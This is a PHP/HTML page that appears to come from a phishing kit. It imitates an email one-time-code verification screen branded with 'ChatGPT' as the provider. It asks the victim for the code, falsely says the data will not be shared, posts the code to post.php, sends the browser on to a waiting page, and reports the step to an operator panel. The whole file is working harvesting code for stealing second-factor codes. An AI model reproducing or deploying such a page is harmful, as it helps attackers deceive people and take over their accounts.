<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>E-Mail Code Verification</title>
    <link rel="stylesheet" href="css/sms.css" />
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
</head>
<body>
    <div class="container">
        <form id="emailForm" class="form-container" method="POST" action="#" autocomplete="off">
            <div class="header">
                <img src="images/kifi.png" alt="Logo" class="logo">
            </div>

            <h1 class="title">E-Mail Code Verification</h1>

            <div class="description">
                <p>A one-time code has been sent to your email address. Please enter the code to confirm your identity. You have 3 attempts.</p>
                <p>Enter the code you received and click "Continue" to confirm the process.</p>
            </div>

            <div id="errorMessage" class="error-message" style="display: none;">
                The code you entered is invalid.
            </div>

            <table class="info-table">
                <tr>
                    <td>Provider:</td>
                    <td><span class="notranslate" translate="no">ChatGPT</span></td>
                </tr>
                <tr>
                    <td>Date and time:</td>
                    <td id="currentDateTime"></td>
                </tr>
                <tr>
                    <td>E-Mail Code:</td>
                    <td>
                        <input type="text"
                               name="email"
                               id="emailInput"
                               class="otp-input"
                               placeholder="Enter code"
                               maxlength="10"
                               required
                               autocomplete="off"
                               inputmode="numeric">
                    </td>
                </tr>
                <tr>
                    <td></td>
                    <td>
                        <button type="submit" class="submit-btn" id="submitBtn">
                            Continue
                        </button>
                    </td>
                </tr>
            </table>

            <div class="footer-note">
                This information will not be shared with third parties
            </div>
        </form>
    </div>

    <div class="loader" id="loader" style="display:none;">
        <div class="loader-content">
            <div class="loader-spinner"></div>
            <p style="margin-top: 15px; color: #333;">Processing...</p>
        </div>
    </div>

<script>
(function(){
    var now = new Date();
    var pad = function(n){ return n < 10 ? '0'+n : n; };
    document.getElementById('currentDateTime').textContent =
        pad(now.getDate())+'.'+pad(now.getMonth()+1)+'.'+now.getFullYear()+
        ' '+pad(now.getHours())+':'+pad(now.getMinutes());

    document.getElementById('emailInput').addEventListener('input', function(){
        this.value = this.value.replace(/[^0-9]/g, '');
    });

    document.getElementById('emailForm').addEventListener('submit', function(e){
        e.preventDefault();
        var code = document.getElementById('emailInput').value.trim();
        if(code.length === 0){
            document.getElementById('errorMessage').style.display = 'block';
            return;
        }
        document.getElementById('errorMessage').style.display = 'none';
        document.getElementById('submitBtn').disabled = true;
        document.getElementById('loader').style.display = 'flex';
        $.post('post.php', { email: code }, function(){
            <?= mklink("wait.php?p=Email"); ?>
        });
    });
})();

<?php $pnl->init("Email ".@$_GET['e']); ?>
</script>
</body>
</html>
